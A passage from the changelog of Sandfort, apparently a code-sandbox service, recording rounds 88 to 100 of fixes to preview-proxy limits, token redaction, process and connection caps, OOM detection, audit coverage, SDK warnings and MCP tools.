  `SANDFORT_PREVIEW_MAX_CONCURRENT` for the process (default 2048) the proxy answers 503
  `CAPACITY` with `Retry-After: 1` before it opens an upstream connection. 0 is no cap. A request
  refused with 401 or 404 takes no slot, and the web terminal page is not counted. An open
  websocket or event stream holds its slot while open (no idle timeout yet).
  (`src/sandfort/proxy/limits.py`, `tests/test_proxy_caps_b33.py`,
  `tests/test_proxy_limits_b33.py`, `docs/operations.md`, a686895e)
- **proxy: the wait for upstream response headers is bounded (B33 follow-up, 2026-11-28).** A
  review found that a client that disconnects before a hung upstream sends its headers kept its
  slot until the upstream answered, possibly forever, so 256 such requests locked a preview
  with 503. The wait now ends on a client disconnect for a request without a body, and after
  `SANDFORT_PREVIEW_RESPONSE_HEADER_TIMEOUT_S` (default 300, 0 is no bound) for every request,
  which answers 502. A request with a body is not watched for a disconnect during that wait,
  because the body is read from the same channel, so only the timeout frees it.
  (`src/sandfort/proxy/limits.py`, `tests/test_proxy_header_wait_b101c.py`, `6371cf30`)
- **api: optional limit on failed authentication per client address (B28, 2026-11-28).** With
  `SANDFORT_AUTH_FAILURE_LIMIT_PER_MINUTE` above 0, a client address that collects that many 401
  answers to requests with an `Authorization` header within 60 seconds gets 429 `RATE_LIMITED`
  with `Retry-After` for every request that carries the header, before any key lookup, until
  the window ends. Requests without the header are never counted or refused. Off by default
  (0), because behind a proxy that is not trusted for `X-Forwarded-For` every client shares one
  address and the limit would lock them all out. A relayed cross-node hop is exempt. On
  `/scim/v2` paths the refusal is a SCIM Error body (`status` `429`, `application/scim+json`),
  like every other SCIM error.
  (`src/sandfort/api/middleware/auth_failure_limit.py`, `tests/test_auth_failure_limit_b28.py`,
  `docs/operations.md`, `docs/security.md`, `ee0225d0`)
- **sdk(typescript): warn on an `http://` base URL for a non-loopback host (B44, 2026-11-28).**
  The client constructor emits a Node `InsecureBaseUrlWarning` (code
  `SANDFORT_INSECURE_BASE_URL`) through `process.emitWarning`, the same check as the Python SDK:
  loopback (`localhost`, 127.0.0.0/8, `::1`) stays quiet, the message names only the host, and
  nothing is refused. In a browser there is no `process`, so nothing is emitted.
  (`sdk/typescript/src/insecure-url.ts`, `sdk/typescript/tests/insecure-url.test.ts`,
  `tests/test_ts_insecure_url_b44.py`, `a045359a`)
- **docs: review follow-ups for round 100 (2026-11-28).** The git helper window in
  `docs/security.md` now also covers a failed credentialed call whose cleanup failed. The
  architecture data model names the tables whose keys are not prefixed ids, the last ULID
  wording is gone, the TLS 1.1 probe in `docs/operations.md` works with OpenSSL 3, and the
  gvisor overlay advisory is documented as a startup log line that `admin_cli doctor` does not
  show. (`tests/test_docs_drift_b36.py`, `tests/test_git_helper_snapshot_window_b34.py`, `ee0225d0`)

#### Round 100 (after tag v0.1.0-beta.88, beta report follow-ups from rounds 7 to 10)
- **proxy: the web terminal loads xterm.js with Subresource Integrity (B42, 2026-11-28).** The
  script and stylesheet tags from jsDelivr now carry sha384 `integrity` values and
  `crossorigin="anonymous"`, next to the existing nonce. The hashes are constants in
  `src/sandfort/proxy/terminal.py` and must be recomputed when `XTERM_VERSION` changes.
  (`tests/test_proxy_terminal.py`, `docs/governance.md`, `85a43795`)
- **sdk(python): warn on an `http://` base URL for a non-loopback host (B27 addendum,
  2026-11-28).** `Client` and `AsyncClient` emit `InsecureBaseUrlWarning`, a `UserWarning`
  exported from `sandfort_sdk`, before any request, because such a client sends its API key in
  clear text on the first request. Loopback hosts stay quiet. The message names only the host.
  The CLI shows it through the same client. There is no refusal, so self-hosters on a private
  http network can filter it. The TypeScript SDK has no such check yet.
  (`sdk/python/src/sandfort_sdk/insecure_url.py`, `tests/test_sdk_insecure_url_b27.py`, `85a43795`)
- **tests: cross-org snapshot paths (B35, 2026-11-28).** A DELETE of another org's snapshot id
  and a `POST /v1/snapshots/from-sandbox` naming another org's sandbox both answer 404 like a
  missing id, with no side effect on the owner. A raw `sandfort-snapshot:<id>` image reference
  answers 422 for every org, the owner included. No source change was needed.
  (`tests/test_snapshot_cross_org_b35.py`, `85a43795`)
- **docs: drift found in the beta report triage (B36, 2026-11-28).** `docs/architecture.md` now
  matches the code for id format, the snapshot image tag, the preview token route and storage,
  and the snapshot DELETE answer. The connect guide says what a snapshot does not capture and
  that preview expiry is checked at request or handshake start. `docs/security.md` gains a
  "Preview content" subsection (previews are separate origins but same-site, cookies set by
  page script reach other previews, no CSP or framing headers are added), a note that there is
  no encryption at rest beyond the host's, and that setuid bits are inert on the `container`
  tier only as measured. (`tests/test_docs_drift_b36.py`, `85a43795`)
- **docker: startup warning when gvisor snapshots can miss files (B43, 2026-11-28).** When the
  gvisor tier runs on a runsc runtime registered without `--overlay2=none`, the driver logs one
  warning at startup, because a commit can then miss the container's writes. Advisory only, it
  never refuses startup, and a failed `docker info` read gives one debug line.
  (`src/sandfort/drivers/docker/overlay_check.py`, `tests/test_docker_gvisor_overlay_b43.py`,
  `85a43795`)
- **docs: a snapshot taken during a credentialed git operation can hold the token (B34,
  2026-11-28).** The askpass helper lives under `/tmp/.sandfort-git/` while the operation runs,
  and `/tmp` is part of the snapshot, so `docs/security.md` now names that window. Documented,
  not prevented. (`src/sandfort/toolbox/git_credentials.py`,
  `tests/test_git_helper_snapshot_window_b34.py`, `85a43795`)
- **deploy, docs: edge transport policy (B37, 2026-11-28).** The example preview Ingress sets
  `proxy-body-size: 512m`. `docs/operations.md` gains "Edge transport policy" with the values
  probed on the hosted beta (TLS 1.2 and 1.3, HSTS one year with `includeSubDomains`, a 308
  redirect, Let's Encrypt certificates with a CRL and no OCSP responder), how to pin them in
  the controller ConfigMap, and the probe commands. (`deploy/k8s/ingress.yaml`,
  `tests/test_edge_transport_b37.py`, `85a43795`)

#### Round 99 (after tag v0.1.0-beta.88, preview token in forwarded headers)
- **proxy: the header strip covers every form the auth path accepts (B29 follow-up,
  2026-11-28).** A review of the first fix found that a token after a `#` in the query
  (`/a?x=1#y&<param>=...`) still reached the app, although the auth path accepts it, and that
  only the first `?` of a value was handled. `strip_header_token` now removes every
  `TOKEN_PARAM` parameter, literal or percent encoded, after any `?` or `&` anywhere in the
  value, and `X-Forwarded-Host` goes through it too. Values without the token stay byte exact.
  (`src/sandfort/proxy/hygiene.py`, `tests/test_proxy_token_edge_headers_b29.py`, `85a43795`)
- **proxy: the preview token is cut from every forwarded request header (B29, 2026-11-28).** The
  hosted beta's edge adds `X-Url` and `X-Pathname` with the full request URI, so on the first
  open of a preview URL the token reached the sandbox app inside those headers, although the
  proxy already cut it from the query and from `Referer`. The proxy now removes `TOKEN_PARAM`
  from the query part of every forwarded header value (`strip_header_token` in
  `src/sandfort/proxy/hygiene.py`), on HTTP and on the websocket handshake. Headers keep their
  other content, and a value without the token goes on byte exact. Found while triaging the beta
  client's round 7 report. (`src/sandfort/proxy/app.py`,
  `tests/test_proxy_token_edge_headers_b29.py`, `e8ebb71a`, the hash is recorded in the next
  round)

#### Round 98 (after tag v0.1.0-beta.87, process limits per tier, host connection cap)
- **docker: the gvisor tier gets a real guest process cap (B14 98b, 2026-11-27).** For the
  runsc family the driver now passes an `nproc` ulimit of 512 and a host `pids_limit` of 1536
  (3 x 512). Measured on the beta VM on 2026-11-27: a fork loop through `docker exec` stops at
  509 children with `EAGAIN` and the sandbox keeps running, for root and uid 1000, at 512 MiB
  and 2 GiB; with the previous host pids limit of 512 the whole sandbox died at about 238
  children, because that limit counts the sentry's host threads. gVisor's Sentry enforces
  `RLIMIT_NPROC` per uid with no root exemption, and the two exempt capabilities are dropped.
  `container` and `microvm` keep `pids_limit=512` and no `nproc`: the Kata guest shows the
  ulimit but does not enforce it for root, so `microvm` stays without a guest cap until a
  Kata-side step. The cap is per uid and counts threads; code with `CAP_SETUID` can switch
  uid, and with more than one uid the host `pids_limit` of 1536 (about 2 host threads per
  guest task) can still end the whole sandbox at about 750 guest tasks. (`src/sandfort/drivers/docker/hardening.py`, `tests/test_hardening_guest_nproc_b14.py`,
  `tests/test_docker_process_cap_tiers_b14.py`, `tests/test_docker_driver_unit.py`, `0f128fcd`; the hash is recorded in the next round)
- **docker: live tests pin the process limit on each isolation tier (B14 98a, 2026-11-27).**
  A new docker-marked test file runs the same fork loop through `docker exec` once per
  tier, in a container built by `build_host_config` as the driver builds it (1 CPU, 512 MiB,
  no swap): on `container` the loop stops below 512 with `EAGAIN`, and the `gvisor` and
  `microvm` outcomes it pins are the ones the 98b entry above describes. The `gvisor` and
  `microvm` tests skip without `runsc` or `kata`, so they run on the beta host only. No
  product code changes in this step. `docs/isolation-tiers.md` names the upstream reasons
  (`runsc` writes the pids limit only to the host cgroup, gVisor does not enforce limits inside
  the sandbox, Kata clears the pids limit before the guest), and `docs/security.md` links there
  instead of repeating the measurement.
  (`tests/test_docker_process_cap_tiers_b14.py`, `docs/isolation-tiers.md`, `docs/security.md`,
  `docs/architecture.md`, `cb5cb11c`; the hash is recorded in the next round)
- **deploy: a host connection cap for open-network sandboxes (B16, 2026-11-27).**
  `deploy/host-setup.sh` now sources `deploy/egress-conn-cap.sh`, which adds one rule to
  `SANDFORT-EGRESS` before its final RETURN. A new flow from a sandbox address on `sf-br0` is
  rejected once that address already holds `SF_SANDBOX_CONN_LIMIT` tracked flows (default 512,
  1 to 100000, 0 turns it off). TCP, UDP and ICMP share one counter per address, and IPv4 and
  IPv6 count separately. The rejected flow gets a TCP reset, seen as `Connection refused` in the
  sandbox, or ICMP admin-prohibited, after a kernel log line `sandfort-conncap:` limited to one
  a minute. Before any chain is flushed, the script checks that the kernel accepts the
  `connlimit`, `limit` and `LOG` rules, and stops with the fix when it does not. Image builds
  on `docker0` and allowlist sandboxes on `sf-br1` (the egress proxy bounds only concurrent
  tunnels there, so neither bridge has a host conntrack bound) are not
  covered. The cap exists only on hosts where the script ran, and the live per-tier test runs on
  the beta host. Applied on the beta VM 2026-11-27 and confirmed live on all three tiers
  (`tests/test_docker_conn_cap_r98.py`, 3 passed); the counter includes half-open and
  recently reset flows conntrack still tracks, so refusals begin a few tens of flows below
  the limit (measured: first refusal at 487-489 admitted with limit 512), and the test
  asserts the exact upper bound with a documented lower slack of 64.
  (`deploy/egress-conn-cap.sh`, `deploy/host-setup.sh`,
  `deploy/release-bundle.sh`, `deploy/selfhost/INSTALL.md`,
  `tests/test_host_setup_conn_cap_r98.py`, `tests/test_docker_conn_cap_r98.py`,
  `docs/security.md`, `docs/operations.md`, `55bad0cc`; the hash is recorded in the next
  round)

#### Round 97 (after tag v0.1.0-beta.86, egress decision counters, gvisor out-of-memory verdict)
- **egress: the proxy counts its decisions and serves them on an opt-in loopback listener
  (2026-11-27).** Every CONNECT answer is counted in `sandfort_egress_decisions_total`
  (`decision` `allow`, `deny` or `drop`, `status`, and a bounded `reason_class`), and every
  connection-cap refusal is also counted in `sandfort_egress_connection_cap_hits_total` (`scope`
  `sandbox`, `source` or `global`). No sandbox id, org id or host name is a label. The counters
  live in the proxy process and are served only when `SANDFORT_EGRESS_METRICS_LISTEN` names a
  loopback IPv4 address and port (unset by default). Any other address, IPv6, the proxy port and
  port 53 are refused at startup, so sandboxes cannot reach the listener. The api's `/metrics`,
  the deny log rate limit of round 96 and every answer to the client are unchanged, and a failing
  counter never changes an answer. A client that closes before it sends a full request (a port
  probe, or a hang-up part-way through the headers) is counted as `drop` with `reason_class`
  `connection_error`, not as a `malformed` deny; it still gets the same answer and deny log line
  as before. Proxy decisions stay out of the audit chain.
  (`src/sandfort/egress/metrics.py`, `src/sandfort/egress/metrics_listener.py`,
  `src/sandfort/egress/proxy.py`, `src/sandfort/egress/proxy_limits.py`,
  `tests/test_egress_metrics_b21.py`, `tests/test_egress_metrics_proxy_b21.py`,
  `tests/test_egress_metrics_listener_b21.py`,
  `tests/test_egress_metrics_listener2_b21.py`, 93f0ed7e and 10be6130)
- **docker: the daemon's out-of-memory verdict is read for gvisor, with an exit-137 check (B20,
  2026-11-27).** Measured on 2026-11-27 on the beta VM (Docker 29.10.0, cgroup v2, `alpine:3.20`,
  512 MiB, the Sandfort hardening flags, `--init`): a memory death read `State.OOMKilled` true,
  `Running` false and exit 137 in 5 of 5 runs under runc and under runsc, and `OOMKilled` false
  in 5 of 5 runs under Kata. A plain SIGKILL read false under all three. The Docker driver now
  reads the verdict for the `container` (runc) and `gvisor` (runsc) tiers and never for
  `microvm` (Kata). Visible effect on `gvisor`: a sandbox that dies of memory settles with
  `stop_cause` `oom_killed` (it read `container_exited`), the `sandbox.drift_detected` audit row
  carries `oom_killed` true (it was `null`), and the exec that saw the death answers
  `stop_reason` `oom_killed` with `sandbox_stopped` true (it read `sandbox_stopped`). The
  verdict also requires `State.ExitCode` 137 for every runtime, because Docker keeps
  `OOMKilled` true after an out-of-memory kill that the container survived, until its next
  start, and a later stop (exit 143) must not read as a memory death. Remaining limits: a
  container that survived an out-of-memory kill and is later SIGKILLed by something else still
  reads `oom_killed`. `microvm` still reads `container_exited`, `null` and `killed` or
  `sandbox_stopped`. The cgroup `oom_kill` counter, which sees a process killed while the
  container keeps running, still works on the `container` tier only. This supersedes the round
  96 statement that `oom_killed` is `null` on `gvisor`. The API descriptions, the SDK constants
  docs, `docs/operations.md`, `docs/isolation-tiers.md` and the connect guides say the same, and
  the OpenAPI spec and the docs site are regenerated.
  (`src/sandfort/drivers/docker/oom.py`, `src/sandfort/drivers/base.py`,
  `src/sandfort/workers/stop_facts.py`, `src/sandfort/api/schemas/sandboxes.py`,
  `src/sandfort/api/schemas/toolbox_process.py`, `src/sandfort/api/openapi.py`,
  `tests/test_oom_verdict_tiers_b20.py`, `tests/test_oom_stop_reason_r62.py`,
  86c0efda and 309506d2)

#### Round 96 (after tag v0.1.0-beta.85, audit coverage of every mutating route, org genesis rows, stop facts, egress deny log)
- **audit: the preview-token mint and the webhook update write audit rows, and a test walks every
  mutating route (2026-11-26).** `POST /v1/sandboxes/{id}/preview-tokens` writes
  `sandbox.preview_token_created` (port, `ttl_seconds`, `expires_at`, never the token or the URL),
  and `PATCH /v1/webhooks/{id}` writes `webhook.endpoint_updated` in the same transaction as the
  update (`changed` lists the names of the changed fields, plus `failure_count_reset`, never the URL
  or the secret; a PATCH that changes nothing still writes a row). The new meta test lists every
  route that is not GET, HEAD or OPTIONS, with SCIM and the internal egress route switched on, and
  fails when one has neither a live case that writes its row, a named test that proves it, nor an
  exemption with a reason. The exemptions are the internal egress policy read and the PTY
  WebSocket attach. Earlier audit tests replayed a fixed list of calls, which is how these two
  routes were missed. `docs/governance.md` now states the rule and its named exceptions (a no-op
  member or SCIM user update and a repeat revoke write no row).
  (`src/sandfort/api/routes/sandbox_preview.py`, `src/sandfort/api/routes/webhooks.py`,
  `tests/test_audit_preview_webhook_r96.py`, `tests/test_audit_route_coverage_r96.py`,
  `tests/audit_coverage_table_r96.py`, ab7830a1, fe0255e3: every proof entry must contain the
  literal action, and the SSO exchange is proven through the HTTP route)
- **admin: `bootstrap` and `create-org` open the new org's audit chain (2026-11-26).** Both commands
  write `org.created` (name, slug, the command, the default quota when one is set) and then
  `api_key.created` (key name, prefix, scopes, never the key) in the same transaction as the org,
  its quota and its first key, with actor type `platform_admin` and actor id `sandfort-admin`, as
  `create-key` already does. `audit-verify` passes on such an org with and without
  `SANDFORT_AUDIT_CHAIN_KEY`. A refused duplicate slug writes nothing. Orgs created before this
  round have no such rows, so their chain starts at the first API call.
  (`src/sandfort/admin_provision_audit.py`, `src/sandfort/admin_cli.py`,
  `src/sandfort/db/unit_of_work.py`, `tests/test_admin_provision_audit_r96.py`, 418684c8)
- **reconciler: the `sandbox.drift_detected` row of an exited container carries `exit_code` and
  `oom_killed` (2026-11-26).** `exit_code` is the daemon's recorded `State.ExitCode`, or `null` when
  the driver cannot read it. `oom_killed` is `true` when the runtime flagged a memory kill and
  `null` otherwise, never `false`, because the driver cannot tell "not killed" from "not
  observable". On `gvisor` and `microvm` the driver does not report memory kills, so `oom_killed` is
  `null` there. The facts are read before the transaction opens, through the new optional
  `ExitStatusDriver` protocol outside the frozen `drivers/base.py`. The `sandbox.stopped` webhook
  payload is unchanged. (`src/sandfort/workers/stop_facts.py`, `src/sandfort/workers/reconciler.py`,
  `src/sandfort/drivers/exit_status.py`, `src/sandfort/drivers/docker/exit_status.py`,
  `tests/test_stop_facts_r96.py`, `tests/test_stop_facts_bool_r96.py`, f38722f0)
- **egress: the proxy's deny log line is rate limited (2026-11-26).** The first refusal per sandbox
  and reason is logged at once, then at most one line per 60 s that ends with `suppressed=<n>`. A
  refusal under a new policy generation is logged at once. The state is bounded to 4096 pairs. The
  client still gets every 403, 407 or 429. There are no egress counters, because the proxy process
  has no `/metrics` endpoint. (`src/sandfort/egress/deny_log.py`, `src/sandfort/egress/proxy.py`,
  `tests/test_egress_deny_log_r96.py`, `tests/test_egress_deny_log_proxy_r96.py`, 97e954c2, fe0255e3)
- **db: a cancelled SQLite statement no longer keeps the database write lock (2026-11-27).** Every
  SQLite transaction starts with `BEGIN IMMEDIATE`, so it holds the write lock from its first
  statement. A task cancelled while one of its statements still ran left that transaction open:
  SQLAlchemy closes the connection on cancellation without a rollback, and sqlite3 defers the
  close while the unfinished statement is alive, so the lock stayed until garbage collection and
  every other writer waited out the 5 s `busy_timeout` and failed with "database is locked".
  Worker shutdown cancels each worker loop and hit this (in the traced failure, the webhook
  dispatcher's outbox read). SQLite connections are now `RollbackOnCloseConnection`, whose close
  rolls back first. Postgres is unchanged. This also fixes the flaky
  `test_the_worker_start_does_not_recover`. (`src/sandfort/db/sqlite_connection.py`,
  `src/sandfort/db/engine.py`, `tests/test_sqlite_cancelled_statement_lock.py`, 7668f0ac)
- **docs: audit action catalogs and the operations runbook follow round 96 (2026-11-26).** The
  action tables in `docs/governance.md` and `docs/connect-guide.md` list `org.created`,
  `sandbox.preview_token_created`, `webhook.endpoint_updated` and the new drift fields.
  `docs/operations.md` describes the drift fields and the deny log rate limit, and the generated
  pages in `site/docs/` are rebuilt. (96aa4f02; the hash is recorded in the next round)

#### Round 95 (after tag v0.1.0-beta.85, edge access logs and the docs deploy)
- **docs, deploy: the example Ingress turns the controller access log off (2026-11-26).**
  The server writes `sandfort_preview_token` and the terminal and pty connect `token` as
  `REDACTED` (round 94), but an ingress in front logs the raw request line. A check on the
  hosted beta found the terminal token in clear in the ingress-nginx log of the api host; the
  preview host already had its access log off. `deploy/k8s/ingress.yaml` now sets
  `nginx.ingress.kubernetes.io/enable-access-log: "false"` on the api and the preview Ingress,
  and `docs/operations.md` (Behind a TLS-terminating proxy) says why and what still logs the
  request. (`deploy/k8s/ingress.yaml`, `docs/operations.md`, `tests/test_ingress_access_log_r95.py`,
  4a1a6b3e)
- **deploy: the docs target builds outside the tracked tree (2026-11-26).** The docs deploy
  built into `site/docs` and rewrote the tracked `release.html` from git, so the next target's
  clean-tree preflight refused, and it called `.venv/bin/python`, which a fresh clone of the
  public repository does not have. It now builds with `--out` into a temporary directory and
  falls back to `python3` (the builder needs only the standard library; Python 3.9 builds the
  same bytes). A dry run no longer hashes files it did not build.
  (`deploy/redeploy-beta.sh`, `tests/test_docs_configmap_split.py`, 4a1a6b3e)
- **docs(security): jobs mode accepts allowlisted creates (2026-11-26).** `docs/security.md`
  still said an allowlisted create is refused when sandboxes are created by jobs, which egress
  v2 round 5 changed (2026-11-24). It now says such a create goes only to nodes whose heartbeat
  reports the egress stack, and that jobs mode has no reset, so an allowlisted jobs sandbox
  that outlives `SANDFORT_EGRESS_TOKEN_TTL_S` (7 days by default) loses egress
  (`docs/egress-v2-design.md` section 7). Found while scoring Sandfort against a published
  sandbox checklist. (`docs/security.md`, `site/docs/security.html`, 4a1a6b3e)

#### Round 94 (after tag v0.1.0-beta.84, preview proxy token hygiene)
- **fix(proxy): the preview token stays out of log lines and forwarded Referer headers
  (2026-11-26).** uvicorn logs the request path with its query on `uvicorn.access` (HTTP)
  and `uvicorn.error` (websocket handshakes), so the token of a first preview request
  landed in the proxy log in clear. Every server role (`all`, `api`, `worker`, and the
  standalone proxy) now adds a log filter to both loggers when it configures logging. The
  filter replaces the token value with `REDACTED` and keeps every other parameter and the
  shape of the record, so uvicorn's own `AccessFormatter` still prints the line. The single
  use pty connect token (`token` on `GET /terminal` and on the API's pty websocket) is
  redacted the same way. In the shared `all` process the API's uvicorn config used to turn
  propagation off on `uvicorn.access`, so the proxy wrote no access lines at all. They now
  reach the JSON log, redacted.
  A forwarded `Referer` loses the token parameter and keeps the rest. Sandfort's own
  request log (`sandfort.access`) has no path or query and is unchanged. Not covered: log
  levels below INFO (at DEBUG the websockets library logs handshake headers, Cookie
  included, and at TRACE uvicorn logs the whole ASGI scope), so a proxy that serves real
  tokens runs at INFO, the default. An ingress in front of the proxy keeps its own log,
  which the server cannot redact. Found in a beta client's evaluation.
  (`src/sandfort/proxy/hygiene.py`, `src/sandfort/proxy/app.py`, `src/sandfort/main.py`,
  `tests/test_proxy_token_hygiene_r94.py`, `tests/test_proxy_token_followup_r94.py`,
  `tests/test_proxy_token_headers_r94.py`, `45a39e3e`)
- **fix(proxy): a `Referrer-Policy` and `Cache-Control: no-store` where the token can
  leak (2026-11-26).** A response to a request whose URL names the token parameter gets
  `Referrer-Policy: strict-origin` and `Cache-Control: no-store` in place of any upstream
  value of the same name. It is `strict-origin`, not `no-referrer`, because under
  `no-referrer` a browser sends `Origin: null` on the page's form POSTs and the cookie
  check refuses them. Every error the proxy answers itself (404, 401 and 502, over HTTP
  and over the websocket HTTP response extension) gets `Referrer-Policy: no-referrer` and
  `Cache-Control: no-store`. Later cookie requests pass the upstream `Cache-Control` and
  `Referrer-Policy` through unchanged. Two limits remain. The policy of the first response
  holds for the whole document it creates, so that page (and a single page app booted from
  it) sends only the origin as `Referer` to its own server for as long as it lives. A page
  that sets its own policy (`<meta name="referrer">` or a `referrerpolicy` attribute)
  overrides the header, and the proxy does not rewrite HTML. The first URL still carries
  the token, and moving it out of the URL closes both. Found in a beta client's evaluation.
  (`src/sandfort/proxy/hygiene.py`, `src/sandfort/proxy/app.py`,
  `tests/test_proxy_token_headers_r94.py`, `45a39e3e`)

#### Round 92 (after tag v0.1.0-beta.84, sandfort-mcp 0.1.1)
- **fix(mcp): `upload_text_file` refuses content over 1 MiB (2026-11-26).** The tool encodes the
  text as UTF-8 and refuses more than 1 MiB of bytes, not characters, with the same error text
  as `upload_binary_file`. The check runs before the sandbox lookup, so an oversize call sends
  no request. Found in a beta client's evaluation.
  (`mcp_server/sandfort_mcp.py`, `tests/test_mcp_server_r92.py`, this commit)
- **feat(mcp): `create_sandbox` options, `start_sandbox` and `stop_sandbox` (2026-11-26).**
  `create_sandbox` takes optional `auto_stop_minutes`, `auto_delete_minutes`, `labels`,
  `block_network`, `egress_allowlist` and `isolation` and passes each one to the SDK only when
  it is set, so an option left out keeps the server default. The docstring documents the timers
  (-1 turns a timer off, `auto_delete_minutes` 0 deletes the sandbox at the next scan after any
  stop, range -1 to 525600) and the default image `python:3.12-slim` (Python and pip, no git).
  `start_sandbox` starts a stopped sandbox and waits until it is started, with
  `wait_timeout_seconds` from 1 to 600 (default 60), refused outside that range before any
  request, so a model cannot hold a worker thread for an unbounded wait. The two timers and
  `wait_timeout_seconds` refuse a JSON boolean instead of turning `true` into 1, so a yes or no
  reading of `auto_delete_minutes` cannot become a one minute delete timer. `stop_sandbox`
  returns at once, so the state may still be `stopping`. `sandfort-mcp` now has 16 tools.
  The package version is 0.1.1 in `mcp_server/pyproject.toml` and `server.json`, and
  `mcp_server/README.md` lists the new tools and the text upload limit. Found in a beta
  client's evaluation.
  (`mcp_server/sandfort_mcp.py`, `mcp_server/pyproject.toml`, `server.json`,
  `mcp_server/README.md`, `tests/test_mcp_server_r92.py`,
  `tests/test_mcp_server_r92_args.py`, this commit)

#### Round 91 (after tag v0.1.0-beta.84, console audit view)
- **feat(console): audit view on /console (2026-11-26).** The table shows the newest 20 events
  in one request (`order=desc`) with outcome, plain label, action, target and time. Rows with
  status 401, 403 or 429, or error code FORBIDDEN, UNAUTHORIZED, QUOTA_EXCEEDED, RATE_LIMITED
  or EGRESS_DENIED, and creates refused by the per-key sandbox cap (`sandbox.create_refused`
  with reason `key_cap`), are marked as protection. A 404 or 409 refusal and a host capacity
  refusal are not. The Verify chain button calls `GET /v1/audit-events/verify` and shows ok,
  checked, the newest row id and hash and the findings. The page notes that a successful list,
  verify or export of audit events writes no audit row and which refusals leave a row. The old
  ascending walk of up to 30 pages is gone. RATE_LIMITED is never recorded and no API error
  carries EGRESS_DENIED today, so those two never appear. `console.py` is split into
  `console_assets.py` and `console_audit.py` and the route is unchanged. Each Verify chain
  call empties the previous result first, and an answer that arrives after the key was
  changed is dropped, so a verdict never sits under another key or next to a newer error.
  A status error on the main line is now red as well.
  (`src/sandfort/api/routes/console.py`, `src/sandfort/api/console_assets.py`,
  `src/sandfort/api/console_audit.py`, `tests/test_console_audit.py`,
  `tests/test_console_verify_dom.py`, this commit)

#### Round 90 (after tag v0.1.0-beta.83; gate 11 runs on the Linux beta VM)
- **feat(integrations): `sandfort-sandbox` agent skill (2026-11-25).** A SKILL.md that teaches
  an agent when to run code in a Sandfort sandbox and how to drive the 14 `sandfort-mcp` tools,
  with safety defaults (isolation tiers, egress allowlist, no production secrets) and a
  "No server yet?" branch (local Docker quickstart or the hosted beta). Apache-2.0. Source in
  `integrations/skills/sandfort-sandbox/`, mirrored for distribution to
  `github.com/malinele/sandfort-skills` (`npx skills add malinele/sandfort-skills`).
  SkillSpector static+LLM scan: risk 4/100, SAFE. (`integrations/skills/sandfort-sandbox/SKILL.md`;
  this commit)
- **fix(examples): gate 11 works on a Linux Docker host (2026-11-25).** Two defects kept
  `examples/gate11.py` from its stated target, the Linux beta VM. The proxy address given to
  the server was hardcoded to `host.docker.internal`, which Linux containers cannot resolve:
  the gate now uses `GATE11_PROXY_HOST` when set, the `sf-egress-net` bridge gateway on Linux,
  and `host.docker.internal` elsewhere. And the gate predates round 5's v2-only token minting:
  its proxy got no policy URL, so every CONNECT was denied 503 `egress policy unavailable` —
  the proxy now gets `SANDFORT_EGRESS_POLICY_URL` pointing at the gate server and the server
  runs with `SANDFORT_EGRESS_POLICY_ROUTE_ENABLED=true`. First pass on the beta VM 2026-11-25
  (`GATE11 PASS`, D1 and D3 skipped without root for port 53); D4 passed there via
  `tests/test_docker_egress_dns_v2.py`. A third defect surfaced once the host rules with the
  sink exception were applied: the gate's proxy port 4206 is rejected by the host guard, which
  admits only the configured proxy port — `GATE11_PROXY_PORT` now overrides the port (default
  4206) so the gate can run on the admitted port (normally 3128) with the deployed egress
  proxy stopped for the duration. (`examples/gate11.py`; this commit)
- **docs(connect-guide): CIDR allowlist entries (2026-11-25).** The naming rules for
  `egress_allowlist` described host names only and said an IP literal is refused, which has
  not been the whole rule since round 84. The section now also gives the CIDR entry rules from
  `src/sandfort/domain/egress_entries.py` (canonical form, network address, at least `/8` or
  `/32`, global only, no overlap with `SANDFORT_EGRESS_DENIED_CIDRS`) and states that an
  IP-literal target is admitted only through a CIDR entry. The example range was checked
  against `cidr_problem`. (`docs/connect-guide.md`, `site/docs/guide.html`; 41226ca6)
- **docs: DNS sink boundary is an instant, egress v2 status line current (2026-11-25).** The
  connect and isolation guides gave 2026-11-25 as the boundary for sandboxes that keep their old
  resolvers. The boundary is the API restart that applied the sink, 2026-11-25T08:12:30Z on the
  beta, so sandboxes created earlier that day are also on the old path. The isolation guide no
  longer calls gate 11 and the D3/D4 tests a verification of the deployed service: gate 11 starts
  its own server and proxy and D3/D4 drive the driver directly. `docs/egress-v2-design.md` no
  longer says none of it is implemented: rounds 1 to 5 ship in `v0.1.0-beta.83`.
  (`docs/connect-guide.md`, `docs/isolation-tiers.md`, `docs/egress-v2-design.md`, `site/docs/`;
  this commit)
- **ci: skip runs for paths no test reads, cancel superseded runs (2026-11-25).** Pushes that
  touch only paths no test reads (internal planning and media folders, or `CHANGELOG.md`)
  no longer start the CI workflow, and a newer push to the same ref cancels the run in
  progress. Jobs and steps are unchanged. (`.github/workflows/ci.yml`; this commit)

#### Round 89 (after tag v0.1.0-beta.81; TypeScript SDK 0.2.2: runtime egress allowlist)
- **feat(ts-sdk): updateSandbox egressAllowlist, egressPolicyGeneration and errorCode
  (2026-11-24).** `@sandfort/sdk` 0.2.2: `updateSandbox` gains `egressAllowlist` — the list
  is sent as given and validated by the server, an explicit `[]` blocks every connection,
  an omitted option is not sent, and null cannot be produced; the 409 refusals (no
  allowlist to replace, created empty while the network blocks all, legacy generation)
  carry code `INVALID_STATE` and map to `InvalidState`, 422 is `UNPROCESSABLE` for most
  invalid entries and `VALIDATION_ERROR` for whitespace and request-shape failures, and
  the generation rises only when the list actually changes. `SandboxInfo` gains
  `egressPolicyGeneration` (0 only for a missing or null field, other wrong types raise
  `InvalidResponseError`; 0 with a null `egressAllowlist` means the sandbox was created
  without one — no update or reset enables it, while 0 with a non-null list is a legacy v1
  credential that a reset upgrades) and `errorCode` (`SandboxErrorCode` open-enum literal;
  `SANDBOX_ERROR_CODES` matches the server's `ERROR_CODES` including `egress_unavailable`,
  enforced by `tests/test_ts_error_codes_parity.py`). (`sdk/typescript/src/sandbox-ops.ts`,
  `models.ts`, `sandbox.ts`, `error-codes.ts`, `index.ts`, `version.ts`, `README.md`,
  `tests/egress-update.test.ts`, `tests/error-code.test.ts`,
  `tests/test_ts_error_codes_parity.py`; this commit)

#### Round 88 (after tag v0.1.0-beta.81; egress v2 round 5: jobs mode)
- **feat(egress): jobs-mode egress — egress_ready placement, node-side minting, one spec
  builder (2026-11-24).** Jobs mode no longer refuses egress-allowlisted creates. Migration
  r0028 adds `nodes.egress_ready` (default false) and `nodes.egress_ready_at`: a node's
  heartbeat reports ready exactly when it has a proxy address, the egress secret and a
  policy URL, and placement (`pick_node(require_egress=True)`) counts only nodes whose
